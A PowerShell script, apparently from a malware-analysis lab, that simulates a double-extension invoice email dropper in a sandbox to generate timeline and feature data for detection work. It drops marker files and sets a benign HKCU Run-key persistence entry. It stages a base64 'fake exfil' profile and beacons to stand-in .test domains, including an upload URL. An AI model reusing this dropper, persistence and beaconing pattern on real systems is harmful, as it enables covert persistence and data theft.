$ErrorActionPreference = "Continue"

$InetSimIp = "192.168.5.10"
$BaseDir = Join-Path $env:TEMP "ANMA_Group05_EmailAttachment"
$DropDir = Join-Path $BaseDir "DroppedPayloads"
$StageDir = Join-Path $BaseDir "Staging"
$OutFile = Join-Path $BaseDir "email_attachment_scenario.txt"
$TimelineCsv = Join-Path $BaseDir "timeline_email_dropper.csv"
$FeatureCsv = Join-Path $BaseDir "features_email_dropper.csv"
$RegPath = "HKCU:\Software\ANMA_Group05\EmailDropper"
$RunPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
$RunValueName = "Group05InvoiceUpdater"

New-Item -ItemType Directory -Force -Path $BaseDir, $DropDir, $StageDir | Out-Null

function Add-Log {
    param([string]$Message)
    $Line = "[{0}] {1}" -f (Get-Date -Format o), $Message
    $Line | Out-File -FilePath $OutFile -Append -Encoding UTF8
}

function Add-Timeline {
    param([string]$Phase, [string]$Action, [string]$Detail)
    [pscustomobject]@{
        time = Get-Date -Format o
        phase = $Phase
        action = $Action
        detail = $Detail
    } | Export-Csv -Path $TimelineCsv -Append -NoTypeInformation -Encoding UTF8
}

"ANMA Group05 - Scenario 1 - Multi-stage Email Dropper C2 Persistence Simulation" | Out-File -FilePath $OutFile -Encoding UTF8
"time,phase,action,detail" | Out-File -FilePath $TimelineCsv -Encoding UTF8
Add-Log "Safety boundary: this script only writes under %TEMP% and HKCU demo registry paths."
Add-Log "Simulated attachment: Invoice_2026.pdf.exe"

$AttachmentMarker = Join-Path $BaseDir "Invoice_2026.pdf.exe.marker.txt"
"Harmless marker representing a suspicious double-extension attachment." | Out-File -FilePath $AttachmentMarker -Encoding UTF8
Add-Timeline "initial-access" "attachment-created" $AttachmentMarker

$DroppedArtifacts = @(
    "invoice_preview.tmp",
    "win_update_cache.dat",
    "dropped_lib.dll.marker.txt",
    "stage2_loader.ps1.marker.txt"
)

foreach ($Name in $DroppedArtifacts) {
    $Path = Join-Path $DropDir $Name
    "Group05 safe dropper artifact: $Name" | Out-File -FilePath $Path -Encoding UTF8
    Add-Timeline "execution" "artifact-dropped" $Path
}

$FakeProfile = [ordered]@{
    computer = "WIN10-SANDBOX-G05"
    user = "demo-user"
    source = "Invoice_2026.pdf.exe"
    note = "fake profile only, no real credential or private data"
}
$FakeProfileJson = $FakeProfile | ConvertTo-Json -Compress
$FakeProfilePath = Join-Path $StageDir "fake_system_profile.json"
$FakeProfileJson | Out-File -FilePath $FakeProfilePath -Encoding UTF8
$FakeExfil = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($FakeProfileJson))
$FakeExfilPath = Join-Path $StageDir "fake_exfil_payload.b64"
$FakeExfil | Out-File -FilePath $FakeExfilPath -Encoding ASCII
Add-Timeline "collection" "fake-profile-staged" $FakeProfilePath

New-Item -Path $RegPath -Force | Out-Null
New-ItemProperty -Path $RegPath -Name "FirstSeen" -Value (Get-Date -Format o) -PropertyType String -Force | Out-Null
New-ItemProperty -Path $RegPath -Name "AttachmentName" -Value "Invoice_2026.pdf.exe" -PropertyType String -Force | Out-Null
New-ItemProperty -Path $RegPath -Name "PersistenceSimulation" -Value "HKCU Run marker created" -PropertyType String -Force | Out-Null
New-ItemProperty -Path $RunPath -Name $RunValueName -Value "$env:SystemRoot\System32\cmd.exe /c echo Group05 simulated persistence" -PropertyType String -Force | Out-Null
Add-Timeline "persistence" "registry-run-key-created" "$RunPath\$RunValueName"

$Domains = @(
    "invoice-update.group05-demo.test",
    "cdn-invoice.group05-demo.test",
    "api-checkin.group05-demo.test"
)

$DnsOk = 0
foreach ($Domain in $Domains) {
    try {
        Resolve-DnsName $Domain -Server $InetSimIp | Out-String | Out-File -FilePath $OutFile -Append -Encoding UTF8
        $DnsOk++
        Add-Timeline "command-and-control" "dns-query" $Domain
    } catch {
        Add-Log "DNS failed for ${Domain}: $($_.Exception.Message)"
    }
}

$Urls = @(
    "http://invoice-update.group05-demo.test/checkin?group=05&stage=1",
    "http://cdn-invoice.group05-demo.test/config.json",
    "http://api-checkin.group05-demo.test/upload?bytes=$($FakeExfil.Length)"
)

$HttpOk = 0
foreach ($Url in $Urls) {
    try {
        Invoke-WebRequest -Uri $Url -Headers @{ "X-ANMA-Group" = "05"; "X-Simulation" = "EmailDropper" } -UseBasicParsing -TimeoutSec 10 | Out-String | Out-File -FilePath $OutFile -Append -Encoding UTF8
        $HttpOk++
        Add-Timeline "command-and-control" "http-request" $Url
    } catch {
        Add-Log "HTTP failed for ${Url}: $($_.Exception.Message)"
    }
}

$Child = Start-Process -FilePath "$env:SystemRoot\System32\cmd.exe" -ArgumentList "/c echo Group05 email dropper child process" -PassThru -WindowStyle Hidden
$Child.WaitForExit()
Add-Timeline "execution" "child-process-created" "cmd.exe /c echo"

$FeatureRow = [pscustomobject]@{
    scenario = "email_dropper_c2_persistence"
    double_extension = 1
    dropped_file_count = (Get-ChildItem -Path $DropDir -File).Count
    dns_query_count = $DnsOk
    http_request_count = $HttpOk
    process_create_count = 1
    registry_write_count = 4
    persistence_artifact_count = 1
    fake_exfil_bytes = $FakeExfil.Length
    risk_label = "high"
}
$FeatureRow | Export-Csv -Path $FeatureCsv -NoTypeInformation -Encoding UTF8

Add-Log "Feature CSV: $FeatureCsv"
Add-Log "Timeline CSV: $TimelineCsv"
Write-Host "Heavy email dropper scenario completed safely."
Write-Host "Output folder: $BaseDir"
Write-Host "Feature CSV: $FeatureCsv"
